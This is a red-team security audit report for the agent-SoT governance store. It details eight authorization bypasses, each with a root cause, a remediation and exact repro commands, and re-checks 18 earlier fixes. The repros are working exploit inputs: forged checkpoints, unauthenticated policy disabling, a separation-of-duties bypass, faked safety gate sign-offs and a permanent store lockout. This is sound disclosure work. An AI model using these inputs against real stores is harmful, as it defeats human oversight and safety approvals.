# agent-SoT Security Red-Team Report (Round 4 / beta.4 Authority Table Audit)

- **Repository:** `https://github.com/lowry77880/agent-SoT` (fresh clone in `/tmp/redteam4-sot`, HEAD `bf6ea1f`)
- **Date:** 2026-12-30 (America/Chicago, UTC-6)
- **Scope:** Outside security review of the new single declarative deny-by-default authority table (`sot_pkg/authority.py`) and unified commit gate (`sot_pkg/commit_gate.py`), full challenge testing (`python3 challenge/run.py`) as agent principals (`tok-agent-active`, `tok-agent-reviewer`, `tok-agent-revoked`) and unauthenticated callers, testing of multi-event/write paths (`append`, `propose`, `stage-write`, `confirm-candidate`, `simulate --commit`, `import-delta`, `import-delta --rebase`, `checkpoint`, `checkpoint --rotate`, custom manifest entity kinds, legacy-mode downgrade), re-verification of all **18 prior repros** from Rounds 1–3, and direct disk tamper detection via `sot.py verify`.

---

## Executive Summary

- **Core 7 Challenge Invariants (direct data/approval/hold-close/conflict-flatten/Verified-interface/hash-chain/revocation):** All **18 prior bypasses** from Rounds 1, 2, and 3 are **CLOSED** on the governed challenge store. No agent-token bypass was found that directly mutates the protected numeric values of `spec.export_pressure.design_pressure`, `system.methanol_injection.reduced_design_pressure`, or `spec.hipps_trip.trip_setpoint`, closes/rescopes `hold.thermal_relief.data.blocks[]`, flattens `system.om_economics.availability_15yr_annualised_pct`, promotes `if.pending_boundary` to `Verified`, or writes as `agent.revoked`. Unregistered entity kinds (`rogue_kind`) are denied fail-closed by `[FR-22.authority_table_denied]`, and custom manifest-registered kinds (`valve`) map to `domain_entity` and enforce `FR-22`.
- **New Confirmed Findings:** **8 confirmed bypasses / authority-table enforcement gaps** (**3 HIGH**, **4 MEDIUM**, **1 LOW**):
  1. **(HIGH)** Unauthenticated / contributor `checkpoint.sealed` via `sot.py append` bypasses `AUTHORITY_TABLE` and `validate_checkpoint_authority()`.
  2. **(HIGH)** Legacy-mode downgrade in `store_has_governance(st)` on policy-governed stores (plus `protect_tier_downgrade` missing tag-based policy tiers).
  3. **(HIGH)** `policy.updated` Separation-of-Duties bypass via unvalidated `change_request_ref`.
  4. **(MEDIUM)** `("approval.recorded", "rejected_alternative")` declared `token_bound_human` in `AUTHORITY_TABLE` but never enforced (and agents can create `Verified` `rejected_alternative` entities).
  5. **(MEDIUM)** `_METADATA_ONLY_DATA_KEYS` allows unauthenticated/agent mutation of `maturity_level`, `completed_gates`, `aliases`, and `page_coverage` (and version bumps) on `Verified` `safety_critical`, hold-blocked, and dual-party entities.
  6. **(MEDIUM)** `authority.py:382` `or can_control_holds(role)` overrides `AUTHORITY_TABLE` role restrictions on `policy.authority`.
  7. **(MEDIUM)** Unprivileged creation of wildcard `hold_item` and `interface_boundary` (`["*"]`, non-existent parties) enables permanent store lockout (governance DoS).
  8. **(LOW)** `is_disallowed_governed_edit()` omits top-level `payload.tags`, allowing unauthenticated/agent tag overwrites on open `hold_item`, `change_request`, and `rejected_alternative`.

---

## 1. Confirmed Findings (HEAD `bf6ea1f`)

### Finding 1 (HIGH): Unauthenticated / contributor `checkpoint.sealed` via `sot.py append` bypasses `AUTHORITY_TABLE` and `validate_checkpoint_authority()`
- **Control Broken:** Checkpoint sealing authority (`FR-22.checkpoint_requires_token`) and `AUTHORITY_TABLE[("checkpoint.sealed", "store")]`.
- **Root Cause:**
  - `AUTHORITY_TABLE[("checkpoint.sealed", "store")]` (`sot_pkg/authority.py:153-157`) declares `principal="token_bound_reviewer_human_on_rotate"`, `roles=("admin", "reviewer")`, `governed_store_only=True`.
  - However, `evaluate_authority_table()` (`sot_pkg/authority.py:380`) only enforces `if scope in ("store", "policy.authority") and rule["principal"] == "token_bound_human":` — it **silently ignores** `"token_bound_reviewer_human_on_rotate"`.
  - `check_cr_governance_events()` (`sot_pkg/gov_rules.py`) has no handler for `checkpoint.sealed`; only `sot.py checkpoint` calls `validate_checkpoint_authority()`.
- **Impact:** Any unauthenticated caller or `contributor` agent (`tok-agent-active`) can append arbitrary `checkpoint.sealed` events directly through `sot.py append`:
  - Supplying the real `state_hash` and `sealed_through_hash` (readable from the store) produces an unauthorized `checkpoint.sealed` event for which `sot.py verify --json` reports `ok: true`.
  - Supplying a bogus `state_hash` permanently poisons `sot.py verify` (`ok: false`, store verification DoS).
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam4-sot/sandboxes/repro-f1
  S=/tmp/redteam4-sot/sandboxes/repro-f1/store

  # Unauthenticated forged checkpoint via append (no --principal-token, role=contributor):
  python3 - <<'PY'
  import json, subprocess, sys
  sys.path.insert(0, "/tmp/redteam4-sot")
  from sot_pkg import core
  S = "/tmp/redteam4-sot/sandboxes/repro-f1/store"
  core.set_root(S)
  evs = core.load_events(include_archive=True)
  last = evs[-1]
  sh = core.compute_state_hash(core.replay(evs))
  ev = [{
      "type": "checkpoint.sealed", "subject": f"checkpoint.{last['seq']:04d}",
      "actor": "unauth.attacker", "role": "contributor",
      "timestamp": "2026-12-30T15:38:01-06:00",
      "rationale": "unauth valid checkpoint via append",
      "evidence": [{"kind": "event", "ref": last["event_id"]}],
      "parents": [last["event_id"]], "input_set": None, "status": "Verified",
      "payload": {
          "sealed_through_event": last["event_id"], "sealed_through_seq": last["seq"],
          "sealed_through_hash": last["hash"], "state_hash": sh, "event_count": len(evs),
      }
  }]
  r = subprocess.run([sys.executable, "/tmp/redteam4-sot/sot.py", "--root", S, "append", "-"],
                     input=json.dumps(ev), capture_output=True, text=True)
  print("append:", r.returncode, r.stdout.strip(), r.stderr.strip())
  v = subprocess.run([sys.executable, "/tmp/redteam4-sot/sot.py", "--root", S, "verify", "--json"],
                     capture_output=True, text=True)
  print("verify:", v.returncode, v.stdout.strip()[:160])
  PY
  ```
- **Observed Result:** `append` exits `0` (`appended evt-0015 checkpoint.sealed checkpoint.0014`) and `sot.py verify --json` exits `0` with `"ok": true`. With a bogus `state_hash`, `append` exits `0` and `sot.py verify --json` permanently fails (`exit 1`, `"ok": false`).
- **Remediation:** Enforce `rule["principal"] == "token_bound_reviewer_human_on_rotate"` directly inside `evaluate_authority_table()` (requiring `actor_assurance == "token_bound"` and `role in ("admin", "reviewer")`, plus `principal_type == "human"` whenever `payload.archive_segment` is present).

---

### Finding 2 (HIGH): Legacy-mode downgrade in `store_has_governance(st)` on policy-governed stores & `protect_tier_downgrade` missing tag-based policy tiers
- **Controls Broken:** Fail-closed governance mode (`governed_store_only` in `AUTHORITY_TABLE`), `policy.updated` / `policy.authority` human-only enforcement, and `FR-22` tag-based `safety_critical` tier protection.
- **Root Cause:**
  - `store_has_governance(st)` (`sot_pkg/gov_conflicts.py:395-409`) checks only `st.get("revoked_principals")`, env vars `SOT_PRINCIPAL_TOKEN`/`SOT_PRINCIPALS_FILE`, `principals.json` inside `core.ROOT`, `interface_boundary`/`hold_item` entities, and `ent_requires_human(ent)` (called with default `authority_policy_mode="off"`).
  - It does **not** check `st.get("policy")` (active in-log `authority_policy`), `rejected_alternative` entities, or tag-based tiers under an active policy, and does not detect an external `principals.json` (stored outside `core.ROOT`, as in `challenge/run.py`).
  - Separately, `evaluate_authority_table()` (`sot_pkg/authority.py:406-411`) calls `ent_requires_human(before)` and `ent_requires_human(after)` with default `authority_policy_mode="off"` instead of `_authority_policy_mode(st)`.
- **Impact:**
  - **2a (Legacy-mode downgrade):** On any store governed by an active in-log `authority_policy` (`mode="enforce"`, `separation_of_duties={"policy_update": true}`) with an external `principals.json` (and no `hold_item`/`interface_boundary`/`revoked_principals`), omitting `--principals-file` and `--principal-token` causes `store_has_governance(st)` to return `False`. `evaluate_authority_table()` then returns early at line 369 (`if rule["governed_store_only"] and not gov_store: return errs`), allowing an **unauthenticated** attacker to forge `approval.recorded` on `policy.authority` and overwrite `policy.updated` to `mode="off"` (and also bypass `baseline.created`, `waiver.granted`, `waiver.closed`, `input_set.defined`/`promoted`, and `rejected_alternative` protections).
  - **2b (Tag-tier stripping):** Even with a token (`tok-agent`), an agent can strip `tags: ["safety_critical"]` from a `Preliminary` entity under an active `authority_policy` (`mode="enforce"`) and mutate its data, because `protect_tier_downgrade` calls `ent_requires_human(before)` with `authority_policy_mode="off"`.
- **Exact Repro:**
  ```bash
  # 2a: Policy-governed store with external principals.json, accessed without --principals-file/--principal-token
  D=/tmp/redteam4-sot/sandboxes/repro-f2
  rm -rf "$D" && mkdir -p "$D"
  S="$D/store"; P="$D/principals.json"
  cat > "$P" <<'JSON'
  {"tokens":{"tok-human-admin":{"actor":"human.admin","role":"admin","principal_type":"human"},"tok-agent":{"actor":"agent.worker","role":"contributor","principal_type":"agent"}}}
  JSON
  python3 sot.py init "$S" --name policy-gov --title "Policy Store"
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-human-admin append - <<'JSON'
  [
    {"type":"policy.updated","subject":"policy.authority","actor":"human.admin","role":"admin","timestamp":"2026-12-30T15:10:00-06:00","rationale":"enable strict policy","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"policy":{"mode":"enforce","policy_admins":["admin"],"separation_of_duties":{"policy_update":true,"change_approval":true}}}},
    {"type":"entity.created","subject":"spec.tagged_safety","actor":"human.admin","role":"admin","timestamp":"2026-12-30T15:10:01-06:00","rationale":"create tag-protected entity","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"kind":"system","title":"Safety System","tags":["safety_critical"],"data":{"setpoint":100}}}
  ]
  JSON

  # Unauthenticated attacker omits --principals-file & --principal-token -> store_has_governance() == False:
  python3 sot.py --root "$S" append - <<'JSON'
  [{"type":"approval.recorded","subject":"policy.authority","actor":"fake.admin2","role":"admin","timestamp":"2026-12-30T15:10:02-06:00","rationale":"forged approval","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"decision":"approved"}}]
  JSON
  python3 sot.py --root "$S" append - <<'JSON'
  [{"type":"policy.updated","subject":"policy.authority","actor":"fake.admin1","role":"admin","timestamp":"2026-12-30T15:10:03-06:00","rationale":"disable policy","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"approval_ref":"evt-0006","policy":{"mode":"off","policy_admins":["contributor","admin"],"separation_of_duties":false}}}]
  JSON

  # 2b: Even while policy is active (on a fresh copy before disabling), tok-agent strips tags=["safety_critical"]:
  python3 sot.py --root "$S2" --principals-file "$P" --principal-token tok-agent append - <<'JSON'
  [{"type":"entity.revised","subject":"spec.tagged_safety","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T15:10:02-06:00","rationale":"strip safety_critical tag","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"tags":[],"data":{"setpoint":999}}}]
  JSON
  ```
- **Observed Result:** Both 2a commands exit `0` (`evt-0006` forged approval, `evt-0007` policy disabled to `mode="off"`). 2b exits `0` (`evt-0006`, `safety_critical` tag stripped and `setpoint` mutated to `999`).
- **Remediation:** In `store_has_governance(st)`, return `True` if `active_policy_from_state(st)` (or `load_authority_policy(st=st)`) has `mode != "off"`, or if `st.get("policy_history")` is non-empty, or if any `rejected_alternative` entity exists, or if `ent_requires_human(ent, authority_policy_mode=mode)` is `True`. Pass `_authority_policy_mode(st)` into `ent_requires_human()` / `ent_human_trigger()` in `authority.py:407-417`.

---

### Finding 3 (HIGH): `policy.updated` Separation-of-Duties bypass via unvalidated `change_request_ref`
- **Control Broken:** Policy Separation of Duties (`separation_of_duties.policy_update` in `sot_pkg/policy.py:240-259`).
- **Root Cause:** When `policy.updated` provides `change_request_ref` (instead of `approval_ref`), `check_policy_update_authority()` (`sot_pkg/policy.py:240-259`) checks only that the referenced entity is a `change_request` with `data.cr_status == "approved"` and `if approver and approver == actor:`. It never validates:
  1. That the CR targets `policy.authority`.
  2. That `approved_by` / `approver` is present (if omitted, `approver` is `None` and the SoD check passes).
  3. That the CR carries an authentic (`is_approval_record_authentic`) token-bound human policy-admin `approval.recorded` event from a distinct actor.
- **Impact:** Under an active `authority_policy` with `mode="enforce"` and `separation_of_duties={"policy_update": true}`, an agent (`tok-agent-active`) can create a dummy `change_request` (`cr.dummy_sod`) already in `cr_status: "approved"` targeting `"dummy.target"` (with no `approved_by`), and a single human admin can pass `"change_request_ref": "cr.dummy_sod"` to `policy.updated` to disable the policy without a second human policy admin.
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam4-sot/sandboxes/repro-f3
  S=/tmp/redteam4-sot/sandboxes/repro-f3/store
  P=/tmp/redteam4-sot/sandboxes/repro-f3/principals.json

  # 1. Human admin installs strict policy with separation_of_duties.policy_update = true:
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-human-admin append - <<'JSON'
  [{"type":"policy.updated","subject":"policy.authority","actor":"human.admin","role":"admin","timestamp":"2026-12-30T15:15:01-06:00","rationale":"install strict policy","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"policy":{"mode":"enforce","policy_admins":["admin"],"separation_of_duties":{"policy_update":true,"change_approval":false}}}}]
  JSON

  # 2. Agent creates dummy CR already in cr_status="approved" targeting "dummy.target" (no approved_by):
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [{"type":"entity.created","subject":"cr.dummy_sod","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T15:15:02-06:00","rationale":"dummy approved CR","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"kind":"change_request","title":"Dummy CR","data":{"cr_status":"approved","targets":["dummy.target"]}}}]
  JSON

  # 3. Single human admin bypasses SoD by referencing cr.dummy_sod:
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-human-admin append - <<'JSON'
  [{"type":"policy.updated","subject":"policy.authority","actor":"human.admin","role":"admin","timestamp":"2026-12-30T15:15:03-06:00","rationale":"bypass SoD with dummy CR","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"change_request_ref":"cr.dummy_sod","policy":{"mode":"off","policy_admins":["admin"],"separation_of_duties":false}}}]
  JSON
  ```
- **Observed Result:** All 3 commands exit `0` (`evt-0015`, `evt-0016`, `evt-0017`); active policy is overwritten to `mode="off"` without a second human policy admin.
- **Remediation:** Require `change_request_ref` on `policy.updated` to target `subject` (`policy.authority`) and to have an authentic (`is_approval_record_authentic`) token-bound human policy-admin `approval.recorded` event from an actor distinct from `ev["actor"]`.

---

### Finding 4 (MEDIUM): `("approval.recorded", "rejected_alternative")` declared `token_bound_human` in `AUTHORITY_TABLE` but never enforced (plus agent creation of `Verified` `rejected_alternative`)
- **Control Broken:** `AUTHORITY_TABLE[("approval.recorded", "rejected_alternative")]` (`sot_pkg/authority.py:209-213`).
- **Root Cause:**
  - `AUTHORITY_TABLE` explicitly declares `("approval.recorded", "rejected_alternative")` with `principal="token_bound_human"`.
  - However, `evaluate_authority_table()` (`authority.py:380`) only enforces `rule["principal"] == "token_bound_human"` when `scope in ("store", "policy.authority")`.
  - Meanwhile, `gov_rules.py:524` hardcodes `("interface_boundary", "hold_item")` and omits `"rejected_alternative"`.
  - Additionally, `gov_rules.py:591` guards `rejected_alternative` only when `before is not None`, so an agent can create a new `rejected_alternative` directly in `status: "Verified"`.
- **Impact:** `tok-agent-active` (or an unauthenticated caller) can create a `Verified` `rejected_alternative` and record `approval.recorded` on it, directly violating the authority table.
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam4-sot/sandboxes/repro-f4
  S=/tmp/redteam4-sot/sandboxes/repro-f4/store
  P=/tmp/redteam4-sot/sandboxes/repro-f4/principals.json

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [{"type":"entity.created","subject":"alt.test1","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T15:10:00-06:00","rationale":"create verified rejected_alternative","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"kind":"rejected_alternative","title":"Test Alt","data":{"option":"Option X","decider":"agent","phase":"FEED","decision_ref":"dec.1","reason":"Too expensive","evidence_refs":["doc.1"],"reopen_conditions":["cost drops"]}}}]
  JSON
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [{"type":"approval.recorded","subject":"alt.test1","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T15:10:01-06:00","rationale":"agent approves rejected_alternative","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"decision":"approved"}}]
  JSON
  ```
- **Observed Result:** Both commands exit `0` (`evt-0015`, `evt-0016`).
- **Remediation:** Enforce `rule["principal"] == "token_bound_human"` in `evaluate_authority_table()` for **all** scopes (not just `"store"` and `"policy.authority"`), and require human approval when creating a `Verified` `rejected_alternative`.

---

### Finding 5 (MEDIUM): `_METADATA_ONLY_DATA_KEYS` allows unauthenticated/agent mutation of `maturity_level`, `completed_gates`, `aliases`, and `page_coverage` (plus version bumps) on `Verified` `safety_critical`, hold-blocked, and dual-party entities
- **Controls Broken:** Invariants 1, 2, and 3 metadata/maturity integrity (`FR-25`, `FR-08`, `FR-22`), plus pending-approval liveness (version bump invalidation).
- **Root Cause:** `gov_rules.py:615, 619, 638, 665` exempt `meta_only` revisions (`_METADATA_ONLY_DATA_KEYS = {"maturity_level", "completed_gates", "aliases", "page_coverage"}`) from `FR-22` (human-only safety-critical), `FR-25` (open holds), and `FR-08` (dual-party).
- **Impact:** An **unauthenticated** caller (or `tok-agent-active`) can revise `spec.hipps_trip` (`Verified`, `safety_critical`), `spec.export_pressure` (blocked by open `hold.thermal_relief`), and `system.methanol_injection` (controlled by `if.custody_transfer`) to forge `maturity_level: "commissioned"`, `completed_gates: [{"gate": "HAZOP", "by": "human.admin"}]`, and `aliases: ["spoofed-alias"]`. Each revision also increments `entity.version` and appends to `entity.history[]`, which invalidates any pending version- or sequence-bound human approvals on those entities (`_approval_eligibility` checks `tv != before.get("version")` and `rec_seq <= last_seq`).
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam4-sot/sandboxes/repro-f5
  S=/tmp/redteam4-sot/sandboxes/repro-f5/store

  for SUBJ in spec.hipps_trip spec.export_pressure system.methanol_injection; do
    ST="Preliminary"; [ "$SUBJ" = "spec.hipps_trip" ] && ST="Verified"
    python3 sot.py --root "$S" append - <<JSON
  [{"type":"entity.revised","subject":"$SUBJ","actor":"unauth.attacker","role":"contributor","timestamp":"2026-12-30T15:10:02-06:00","rationale":"stamp fake gates/maturity","evidence":[],"parents":[],"input_set":null,"status":"$ST","payload":{"data":{"maturity_level":"commissioned","completed_gates":[{"gate":"HAZOP","by":"human.admin"}],"aliases":["spoofed-alias"]}}}]
  JSON
  done
  ```
- **Observed Result:** All 3 unauthenticated revisions exit `0` (`evt-0015`, `evt-0016`, `evt-0017`).
- **Remediation:** Do not exempt `maturity_level` / `completed_gates` (or unauthenticated metadata edits) from `FR-22`/`FR-25`/`FR-08` on `Verified` or governed entities; require at least a token-bound reviewer/human for gate/maturity sign-offs.

---

### Finding 6 (MEDIUM): `authority.py:382` `or can_control_holds(role)` overrides declared `roles` in `AUTHORITY_TABLE` for `policy.authority`
- **Control Broken:** `AUTHORITY_TABLE[("approval.recorded", "policy.authority")]` role restriction (`sot_pkg/authority.py:189-193, 382`).
- **Root Cause:** `AUTHORITY_TABLE[("approval.recorded", "policy.authority")]` and `AUTHORITY_TABLE[("policy.updated", "store")]` declare `roles=("admin", "owner", "architect", "governance", "lead")` (explicitly excluding `"reviewer"`). However, `evaluate_authority_table()` (`authority.py:382`) evaluates `role_ok = (allowed_roles is None) or (role in allowed_roles) or can_control_holds(role)`. Because `can_control_holds("reviewer")` is `True`, `"reviewer"` bypasses `allowed_roles`.
- **Impact:** A `human` `reviewer` (`tok-human-party-a`) can append `approval.recorded` on `policy.authority` despite `AUTHORITY_TABLE` restricting it to policy-admin roles. (`policy.updated` is still blocked by `policy.py:_is_policy_admin()`, showing a check outside the table that disagrees with `authority.py:382`.)
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam4-sot/sandboxes/repro-f6
  S=/tmp/redteam4-sot/sandboxes/repro-f6/store
  P=/tmp/redteam4-sot/sandboxes/repro-f6/principals.json

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-human-party-a append - <<'JSON'
  [{"type":"approval.recorded","subject":"policy.authority","actor":"alice.party_a","role":"reviewer","timestamp":"2026-12-30T15:10:00-06:00","rationale":"reviewer approving policy.authority","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"decision":"approved"}}]
  JSON
  ```
- **Observed Result:** Exits `0` (`appended evt-0015 approval.recorded policy.authority`).
- **Remediation:** Remove `or can_control_holds(role)` from `authority.py:382` so `rule["roles"]` is strictly enforced as declared.

---

### Finding 7 (MEDIUM): Unprivileged creation of wildcard `hold_item` and `interface_boundary` enables permanent store lockout (governance DoS)
- **Control Broken:** Store availability / governance scope integrity (`FR-25`, `FR-08`).
- **Root Cause:** `gov_rules.py:596` (`hold_item`) and `gov_rules.py:656` (`interface_boundary`) only enforce human/dual-party restrictions on revisions (`before is not None`), not on `entity.created`.
- **Impact:** `tok-agent-active` (contributor, agent) can create a `Verified` open `hold_item` with `blocks: ["*"]` AND a `Preliminary` `interface_boundary` with `parties: ["Ghost_A", "Ghost_B"]` and `controlled_targets: ["*"]`. Because modifying or retiring `if.dos_all` requires dual-party approvals from non-existent parties `"Ghost_A"` and `"Ghost_B"`, even `human.admin` is permanently locked out from editing any entity or retiring the rogue boundary via CLI.
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam4-sot/sandboxes/repro-f7
  S=/tmp/redteam4-sot/sandboxes/repro-f7/store
  P=/tmp/redteam4-sot/sandboxes/repro-f7/principals.json

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [
    {"type":"entity.created","subject":"hold.dos_all","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T15:15:04-06:00","rationale":"wildcard hold","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"kind":"hold_item","title":"Wildcard Hold","data":{"hold_kind":"HOLD","hold_status":"open","owner":"agent.worker","blocks":["*"]}}},
    {"type":"entity.created","subject":"if.dos_all","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T15:15:05-06:00","rationale":"wildcard interface","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"kind":"interface_boundary","title":"Wildcard IF","data":{"parties":["Ghost_A","Ghost_B"],"controlled_targets":["*"]}}}
  ]
  JSON
  ```
- **Observed Result:** Exits `0` (`evt-0015`, `evt-0016` appended).
- **Remediation:** Require token-bound human reviewer/admin authority to create `interface_boundary` entities (and require reviewer/admin — or disallow `*` wildcards for contributors — when creating `hold_item`).

---

### Finding 8 (LOW): `is_disallowed_governed_edit()` omits top-level `payload.tags` on `hold_item`, `change_request`, and `rejected_alternative`
- **Control Broken:** Deny-by-default governed entity protection (`sot_pkg/gov_conflicts.py:37-58`).
- **Root Cause:** `is_disallowed_governed_edit()` checks `title` and `refs`, but omits top-level `tags`. `GOVERNED_FREE_DATA_KEYS` excludes `"tags"` for `hold_item`, `change_request`, and `rejected_alternative`, and `hold_item` is also excluded from `FR-22`/`FR-25` checks at `gov_rules.py:625, 638`.
- **Impact:** An unauthenticated caller or `tok-agent-active` can overwrite top-level `tags` on open `hold.thermal_relief`, `change_request`, and `rejected_alternative`.
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam4-sot/sandboxes/repro-f8
  S=/tmp/redteam4-sot/sandboxes/repro-f8/store

  python3 sot.py --root "$S" append - <<'JSON'
  [{"type":"entity.revised","subject":"hold.thermal_relief","actor":"unauth.attacker","role":"contributor","timestamp":"2026-12-30T15:10:03-06:00","rationale":"overwrite tags on open hold","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"tags":["tampered-tag"],"data":{}}}]
  JSON
  ```
- **Observed Result:** Exits `0` (`appended evt-0015 entity.revised hold.thermal_relief`).
- **Remediation:** Add `if "tags" in p and p.get("tags") != before.get("tags") and "tags" not in free_keys: return True` to `is_disallowed_governed_edit()`.

---

## 2. Re-Verification of All 18 Prior Repros (Rounds 1–3)

Every prior bypass from Rounds 1, 2, and 3 was re-tested on HEAD `bf6ea1f` against fresh challenge sandboxes:

| Prior ID | Summary | Status | Observed Result |
| --- | --- | --- | --- |
| **R1-B1 (CRITICAL)** | Principal forgery via `append` (`human`/`token_bound`) | **CLOSED** | `exit 2`: `[FR-22.identity_binding] event actor 'human.admin' does not match token-bound principal 'agent.worker'` |
| **R1-B2 (CRITICAL)** | `import-delta` (and `--rebase`) skipping governance/identity | **CLOSED** | `exit 2`: `[FR-22.identity_binding] import-delta event actor 'human.admin' does not match token-bound principal 'agent.worker'` |
| **R1-B3 (HIGH)** | `simulate --commit` per-item `actor`/`role` forgery | **CLOSED** | `exit 2`: `[FR-22.identity_binding] event actor 'human.admin' does not match token-bound principal 'agent.worker'` |
| **R1-B4 (HIGH)** | `hold_item.data.blocks[]` unprotected while open | **CLOSED** | `exit 2`: `[FR-25.hold_scope_protected]` |
| **R1-B5 (MED-HIGH)** | `tok-agent-reviewer` closes open hold | **CLOSED** | `exit 2`: `[FR-22.human_principal_required] close/release open hold_item` |
| **R1-B6 (MEDIUM)** | Unauthenticated `conflict_resolution` in `field_provenance` | **CLOSED** | `exit 2`: `[FR-12.conflict_flattening_blocked] cannot embed 'conflict_resolution'` |
| **R2-B1 (CRITICAL)** | `interface_boundary.data.party_actors` edit + pre-creation CR approval | **CLOSED** | `exit 2`: `[FR-22.human_principal_required]` AND `[FR-08.approval_target_must_exist]` |
| **R2-B2 (HIGH)** | Two-step `conflict_resolution` pre-injection | **CLOSED** | `exit 2`: `[FR-12.conflict_flattening_blocked] cannot embed 'conflict_resolution'` |
| **R2-B3 (HIGH)** | Unauthenticated `checkpoint` as `agent.revoked` | **CLOSED** | `exit 2`: `[FR-22.principal_revoked] actor 'agent.revoked' has been revoked` |
| **R3-F1 (HIGH)** | Unauthenticated `policy.updated` + `approval.recorded` on `policy.authority` *(on governed challenge store)* | **CLOSED** *(on governed store; see new Finding 2a for policy-only store downgrade)* | `exit 2`: `[FR-22.human_principal_required] policy.updated (store)` / `approval.recorded (policy.authority)` |
| **R3-F2 (HIGH)** | `_is_candidate_only_revision()` piggyback for `field_provenance`, `title`, `tags`, `refs` | **CLOSED** | `exit 2`: `[FR-22.human_principal_required] governed revision of 'Verified' entity` |
| **R3-F3 (HIGH)** | `conflict.resolved` on non-conflicted hold-blocked field | **CLOSED** | `exit 2`: `[FR-12.conflict_not_open]` |
| **R3-F4 (HIGH)** | `clone_state_shallow()` dropping in-log `policy` for `Verified` tag | **CLOSED** | `exit 2`: `[FR-22.human_principal_required]` *(see Finding 2b for `Preliminary` tag strip)* |
| **R3-F5 (MED-HIGH)** | `competing[]` replacement on open conflict | **CLOSED** | `exit 2`: `[FR-12.conflict_competing_append_only]` |
| **R3-F6 (MEDIUM)** | `Preliminary` `governance_tier` stripping | **CLOSED** | `exit 2`: `[FR-22.human_principal_required] strip/downgrade governance tier` |
| **R3-F7 (MEDIUM)** | `input_set.defined` with `overrides` as `tok-agent-reviewer` | **CLOSED** | `exit 2`: `[FR-25.hold_blocks_write]` AND `[FR-22.governed_input_set_requires_token_human]` |
| **R3-F8 (MEDIUM)** | `waiver.granted`, `baseline.created`, `rejected_alternative` revision as agent | **CLOSED** | `exit 2`: `[FR-22.human_principal_required]` on all three |
| **R3-F9 (LOW)** | `checkpoint --rotate` as `tok-agent-reviewer` | **CLOSED** | `exit 2`: `[FR-22.human_principal_required] checkpoint --rotate on governed store requires principal_type='human'` |

---

## 3. Direct Disk Edits & `sot.py verify` Detection (Invariant 6)

| Disk-Tampering Test | `sot.py verify --json` Result | Exit Code | Notes |
| --- | --- | --- | --- |
| Mid-log edit (`"v": 133` -> `"v": 999` in `events/events.jsonl`) | `ok: false`, `"evt-0011: hash mismatch"` | `1` | **Detected.** |
| Tail truncation (delete `evt-0014` `principal.revoked`) **without** `--anchor` | `ok: true` (`total_events: 13`) | `0` | **Not detected** — expected cryptographic limit without external anchor. |
| Tail truncation (delete `evt-0014`) **with** `sot.py anchor export` + `verify --anchor` | `ok: false` | `1` | **Detected.** |

---

## 4. Near-Misses & Authority Table Clarity Issues

1. **Architectural split between `AUTHORITY_TABLE` and `evaluate_authority_table()` (root cause of Findings 1, 4, 6):** `AUTHORITY_TABLE` declares 11 rule fields (`principal`, `roles`, `dual_party`, `require_cr`, `check_holds`, `check_conflicts`, `check_verified_safety`, `protect_tier_downgrade`, `free_data_keys`, `governed_store_only`, `require_authentic_approvals`), but `evaluate_authority_table()` only executes 3 of them (`scope in ("store", "policy.authority")`, `waiver.granted` holds, and `protect_tier_downgrade`). The remaining flags and custom `principal` strings (`"token_bound_reviewer_human_on_rotate"`, `"token_bound_human_on_overrides"`, `"token_bound_human_on_protected"`) are inert data in `authority.py` and rely on imperative checks in `gov_rules.py`, `gov_conflicts.py`, `policy.py`, and `commit_gate.py`. Consolidating flag execution into `evaluate_authority_table()` will eliminate table-vs-code drift.
2. **Wildcard `interface_boundary` on `entity.created`:** `gov_rules.py:665` only calls `_check_dual_party()` when `has_gov_data_change` is `True` (which requires `t == "entity.revised"`). Agents are still blocked by `FR-22` on `Verified` creation, but a single human can create a new `Verified` entity matching a wildcard `interface_boundary` (`controlled_targets: ["system.*"]`) without dual-party sign-off.
3. **`protect_tier_downgrade` key list mismatch (`authority.py:413` vs `gov_principals.py:322`):** `ent_human_trigger` checks `approval_tier`, `governance_tier`, `criticality`, `safety_critical`, and `commercial_commitment`, whereas `authority.py:413` checks `("governance_tier", "safety_tier", "safety_class")` when `ent_requires_human(after)` remains True.
